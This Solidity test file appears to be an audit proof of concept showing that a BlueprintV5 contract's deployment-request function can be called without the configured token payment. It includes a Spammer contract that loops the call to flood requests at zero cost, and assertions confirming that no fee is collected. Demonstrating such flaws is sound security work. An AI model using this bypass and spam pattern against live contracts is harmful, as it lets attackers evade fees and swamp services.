// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Spammer_298_L04_r1 {
    BlueprintV5 public bp;
    constructor(address _bp) { bp = BlueprintV5(_bp); }
    function spam(uint256 n, bytes32 seed) external {
        for (uint256 i = 0; i < n; i++) {
            bytes32 pid = keccak256(abi.encode(seed, i));
            bp.createProjectIDAndDeploymentRequest(pid, "cHJvcG9zYWw=", "https://server.example");
        }
    }
}

contract Exploit_298_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Admin sets up a real payment requirement for agent creation.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Malicious external contract.
        Spammer_298_L04_r1 spammer = new Spammer_298_L04_r1(address(blueprint));
        _attacker(address(spammer));

        // 1) Bypass: call the free deployment-request entrypoint without payment.
        bytes32 pid = keccak256("bypass-pid");
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createProjectIDAndDeploymentRequest(bytes32,string,string)")),
            pid, "cHJvcG9zYWw=", "https://server.example"
        );
        uint256 before = blueprint.totalDeploymentRequest();
        bool ok = _bypass("freeDeploymentRequest", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(blueprint.totalDeploymentRequest(), before + 1, "no request created via bypass");

        // 2) Loop spam from an external contract, still with zero payment.
        uint256 before2 = blueprint.totalDeploymentRequest();
        uint256 feeBefore = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());
        spammer.spam(5, keccak256("spam-seed"));
        assertEq(blueprint.totalDeploymentRequest(), before2 + 5, "spam did not create requests");
        assertEq(mockToken.balanceOf(address(spammer)), 0, "spammer paid tokens");
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), feeBefore, "fee wallet received payment");
    }
}
